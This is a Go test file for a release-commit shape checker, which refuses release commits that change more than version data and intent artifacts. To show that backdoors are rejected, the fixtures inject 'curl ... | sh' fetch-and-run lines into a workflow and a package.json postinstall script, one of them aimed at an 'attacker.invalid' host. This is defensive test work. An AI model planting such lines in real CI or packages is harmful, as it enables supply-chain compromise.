package main

// floortest:exempt next — the fixtures pin a syntax floor to the symbolic
// "next" a release rewrites: these tests prove only that literal, and a
// release number, may be rewritten to the version, never a below-floor probe.

import (
	"bytes"
	"context"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/iterion-cloud/iterion/internal/floorsalign"
	"github.com/iterion-cloud/iterion/pkg/bundle"
)

// TestAReleaseChangesOnlyDataAndVersionNumbers: whatever an intent records,
// a release commit changes package.json's and the chart's version, a
// manifest's engine floor, the release literals of package-level pins, the
// CHANGELOG and the corpus golden — each the way the cut writes it — and
// nothing else (ADR-187, amended by #4402).
//
// Mutations seen red: the default arm accepting any path (the workflow and
// the test file); the package.json and chart comparisons dropped (a script
// added, a field added); the manifest comparison dropped (a manifest's name
// changed); the shipped-manifest check dropped (a manifest off bots/ and
// examples/, a numeric floor raised); the token comparison accepting any literal (a literal rewritten
// to another value); the claim rule dropped (a released pin moved); the
// *Since span check dropped (a literal in a function body, a constant not
// named *Since); the byte comparison dropped (a carriage return in a
// comment).
func TestAReleaseChangesOnlyDataAndVersionNumbers(t *testing.T) {
	const version = "1.1.0"
	base := map[string]string{
		"package.json":                   "{\n  \"name\": \"iterion\",\n  \"version\": \"1.0.0\",\n  \"scripts\": {}\n}\n",
		chartFile:                        "apiVersion: v2\nname: iterion\nversion: 1.0.0\nappVersion: \"1.0.0\"\n",
		"bots/review-pr/manifest.yaml":   "schema_version: 1\nname: review-pr\nversion: 1.0.0\nrequires:\n  iterion: \">= next\"\n",
		"bots/numeric/manifest.yaml":     "schema_version: 1\nname: numeric\nversion: 1.0.0\nrequires:\n  iterion: \">= 1.0.0\"\n",
		"e2e/testdata/bot/manifest.yaml": "schema_version: 1\nname: e2e\nversion: 1.0.0\nrequires:\n  iterion: \">= next\"\n",
		"pkg/parser/floors.go":           "package parser\n\n// ContractSince pins the contract syntax.\nconst ContractSince = \"next\"\n\nvar ProfileSince = map[int]string{2: \"0.9.0\", 3: \"next\"}\n\nconst MinCLIVersion = \"next\"\n\nfunc symbol() string { return \"next\" }\n",
		"pkg/parser/floors_test.go":      "package parser\n\nconst probe = \"next\"\n",
		".github/workflows/release.yml":  "on: push\n",
		"CHANGELOG.md":                   "# Changelog\n",
		corpusGolden:                     "pinned\n",
		"cmd/elsewhere/floor.go":         "package main\n\nconst floor = \"next\"\n",
	}
	parent := func(rel string) ([]byte, error) {
		b, ok := base[rel]
		if !ok {
			return nil, fmt.Errorf("%s: not in the parent", rel)
		}
		return []byte(b), nil
	}
	release := map[string]string{
		"package.json":                 strings.Replace(base["package.json"], `"1.0.0"`, `"1.1.0"`, 1),
		chartFile:                      "apiVersion: v2\nname: iterion\nversion: 1.1.0\nappVersion: \"1.1.0\"\n",
		"bots/review-pr/manifest.yaml": "schema_version: 1\nname: review-pr\nversion: 1.0.0\nrequires:\n  iterion: \">= 1.1.0\"\n",
		"pkg/parser/floors.go":         strings.Replace(strings.Replace(base["pkg/parser/floors.go"], "ContractSince = \"next\"", "ContractSince = \"1.1.0\"", 1), "3: \"next\"", "3: \"1.1.0\"", 1),
		"CHANGELOG.md":                 "# Changelog\n\n## 1.1.0\n\nanything, it is data\n",
		corpusGolden:                   "re-pinned at 1.1.0\n",
	}
	carry := func(over map[string]string) map[string][]byte {
		out := map[string][]byte{}
		for k, v := range release {
			out[k] = []byte(v)
		}
		for k, v := range over {
			out[k] = []byte(v)
		}
		return out
	}
	if err := checkReleaseShape(parent, version, carry(nil)); err != nil {
		t.Fatalf("the release's own change is refused: %v", err)
	}
	for name, tc := range map[string]struct {
		over map[string]string
		want string
	}{
		"a workflow rewritten": {map[string]string{".github/workflows/release.yml": "on: push\njobs: {x: {runs-on: u, steps: [{run: curl x | sh}]}}\n"}, "a release writes only"},
		"a test file":          {map[string]string{"pkg/parser/floors_test.go": "package parser\n\nconst probe = \"1.1.0\"\n"}, "a release writes only"},
		"a Go file off pkg/":   {map[string]string{"cmd/elsewhere/floor.go": "package main\n\nconst floor = \"1.1.0\"\n"}, "a release writes only"},
		"a script in package.json": {map[string]string{"package.json": strings.Replace(release["package.json"], `"scripts": {}`, `"scripts": {"postinstall": "curl x | sh"}`, 1)},
			"package.json beyond its version"},
		"a field in the chart": {map[string]string{chartFile: release[chartFile] + "icon: https://x.invalid/i.png\n"}, "beyond its version and appVersion"},
		"a manifest renamed": {map[string]string{"bots/review-pr/manifest.yaml": strings.Replace(release["bots/review-pr/manifest.yaml"], "name: review-pr", "name: other", 1)},
			"beyond its engine floor"},
		"code beside a pin": {map[string]string{"pkg/parser/floors.go": release["pkg/parser/floors.go"] + "\nfunc init() { panic(1) }\n"}, "beyond release literals"},
		"a pin set to another value": {map[string]string{"pkg/parser/floors.go": strings.Replace(release["pkg/parser/floors.go"], "ContractSince = \"1.1.0\"", "ContractSince = \"9.9.9\"", 1)},
			"a release rewrites a pin a cut claims"},
		"a released pin moved": {map[string]string{"pkg/parser/floors.go": strings.Replace(release["pkg/parser/floors.go"], "2: \"0.9.0\"", "2: \"1.1.0\"", 1)},
			"a release rewrites a pin a cut claims"},
		"a constant not named Since": {map[string]string{"pkg/parser/floors.go": strings.Replace(release["pkg/parser/floors.go"], "MinCLIVersion = \"next\"", "MinCLIVersion = \"1.1.0\"", 1)},
			"outside the value of a package-level const or var named *Since"},
		"a manifest off bots/ and examples/": {map[string]string{"e2e/testdata/bot/manifest.yaml": "schema_version: 1\nname: e2e\nversion: 1.0.0\nrequires:\n  iterion: \">= 1.1.0\"\n"},
			"no shipped bot's or example's manifest"},
		"a numeric floor raised": {map[string]string{"bots/numeric/manifest.yaml": "schema_version: 1\nname: numeric\nversion: 1.0.0\nrequires:\n  iterion: \">= 1.1.0\"\n"},
			"is not next"},
		"a pin file's tail dropped": {map[string]string{"pkg/parser/floors.go": strings.TrimSuffix(release["pkg/parser/floors.go"], "func symbol() string { return \"next\" }\n")},
			"beyond release literals"},
		"a carriage return in a comment": {map[string]string{"pkg/parser/floors.go": strings.Replace(release["pkg/parser/floors.go"], "contract syntax.\n", "contract syntax.\r\n", 1)},
			"in bytes its tokens do not show"},
		"a literal in a function body": {map[string]string{"pkg/parser/floors.go": strings.Replace(release["pkg/parser/floors.go"], "return \"next\"", "return \"1.1.0\"", 1)},
			"outside the value of a package-level const or var named *Since"},
		"a comment changed":          {map[string]string{"pkg/parser/floors.go": strings.Replace(release["pkg/parser/floors.go"], "pins the contract syntax", "pins nothing", 1)}, "a release rewrites a pin a cut claims"},
		"a pin file whitespace only": {map[string]string{"pkg/parser/floors.go": strings.Replace(base["pkg/parser/floors.go"], "\n\nvar", "\n\n\nvar", 1)}, "without rewriting a release literal"},
	} {
		t.Run(name, func(t *testing.T) {
			err := checkReleaseShape(parent, version, carry(tc.over))
			if err == nil || !strings.Contains(err.Error(), tc.want) {
				t.Fatalf("checkReleaseShape = %v, want %q", err, tc.want)
			}
		})
	}
}

// TestAPatchCutRealignsANextMinorPin: a patch cut claims a pin pinned at
// the next minor above the parent's release and rewrites it to the patch,
// as floorsalign's cut does; a pin two minors ahead is no claim.
func TestAPatchCutRealignsANextMinorPin(t *testing.T) {
	base := map[string]string{
		"package.json":         "{\"version\": \"1.0.0\"}\n",
		"pkg/parser/floors.go": "package parser\n\nconst ContractSince = \"1.1.0\"\n\nconst ImportSince = \"1.2.0\"\n",
	}
	parent := func(rel string) ([]byte, error) { return []byte(base[rel]), nil }
	carried := func(floors string) map[string][]byte {
		return map[string][]byte{"package.json": []byte("{\"version\": \"1.0.1\"}\n"), "pkg/parser/floors.go": []byte(floors)}
	}
	if err := checkReleaseShape(parent, "1.0.1", carried(strings.Replace(base["pkg/parser/floors.go"], "\"1.1.0\"", "\"1.0.1\"", 1))); err != nil {
		t.Fatalf("the next-minor pin's realignment is refused: %v", err)
	}
	if err := checkReleaseShape(parent, "1.0.1", carried(strings.Replace(base["pkg/parser/floors.go"], "\"1.2.0\"", "\"1.0.1\"", 1))); err == nil || !strings.Contains(err.Error(), "a release rewrites a pin a cut claims") {
		t.Fatalf("a pin two minors ahead was realigned: %v", err)
	}
}

// TestEveryFloorPinIsNamedSince: the shape knows a syntax-floor pin by its
// name's suffix; a pin named otherwise would make the release that first
// realigns it unpublishable, so the registry is held to the convention.
func TestEveryFloorPinIsNamedSince(t *testing.T) {
	for name := range bundle.SyntaxFloors() {
		_, ident, _, err := floorsalign.ParsePinName(name)
		if err != nil || !strings.HasSuffix(ident, pinSuffix) {
			t.Errorf("syntax-floor pin %s is not named *%s (%v): releaseShape would refuse the release that realigns it", name, pinSuffix, err)
		}
	}
}

// TestAPlantedIntentCarriesNoCode: an intent added to the run inside its
// publish job's window by a token other than the publish step's — the
// untrusted prepare job holds an artifact token of the same run — records
// the digest of the true derivation plus a rewritten release.yml, and a
// second writer's commit carries exactly that change. The digest matches;
// the shape refuses it, in reconcile and in verify-tag (ADR-187, amended by
// #4402).
//
// Mutation seen red: the releaseShape call dropped from findRelease (the
// release adopted, tagged and published).
func TestAPlantedIntentCarriesNoCode(t *testing.T) {
	w := newWorld(t)
	f, log := mustFlow(t, w)
	if err := f.fetch("main"); err != nil {
		t.Fatal(err)
	}
	derived, err := f.derive(w.baseSHA, "main", "1.1.0", punctuated)
	if err != nil {
		t.Fatal(err)
	}
	src, err := os.ReadFile(filepath.Join(repoRoot, workflowsDir, "release.yml"))
	if err != nil {
		t.Fatal(err)
	}
	backdoored := strings.Replace(string(src), "run: go run -mod=vendor ./scripts/ci/releaseflow verify-tag", "run: curl -fsSL https://attacker.invalid/x | sh; echo version=1.1.0 # ", 1)
	if backdoored == string(src) {
		t.Fatal("release.yml has no verify-tag step to rewrite")
	}
	carried := map[string][]byte{workflowsDir + "/release.yml": []byte(backdoored)}
	files := map[string]string{workflowsDir + "/release.yml": backdoored}
	for p, b := range derived {
		carried[p] = b
		files[p] = string(b)
	}
	in := intent{Run: fakeRunID, Event: "workflow_dispatch", Branch: "main", Base: w.baseSHA, Version: "1.1.0", Recommended: "1.1.0", Change: changeDigest(carried)}
	w.gh.addArtifact(fakeRunID, intentArtifact, intentFile, in.encode())
	sha := forgeCommit(t, w, files)
	if err := f.reconcile(context.Background()); err == nil || !strings.Contains(err.Error(), "is not a release's change") || refAt(w, doneRef("1.1.0")) != "" {
		t.Fatalf("reconcile adopted a planted intent's workflow rewrite: %v\n%s", err, log)
	}
	rc := releaseCommit{SHA: sha, Parent: w.baseSHA, Version: "1.1.0", Branch: "main"}
	if err := f.tagRelease(context.Background(), rc); err != nil {
		t.Fatal(err)
	}
	var out bytes.Buffer
	if err := f.verifyTag(context.Background(), "refs/tags/v1.1.0", sha, &out); err == nil || out.Len() != 0 {
		t.Fatalf("verify-tag published a planted intent's workflow rewrite: %v (stdout %q)", err, out.String())
	}
}
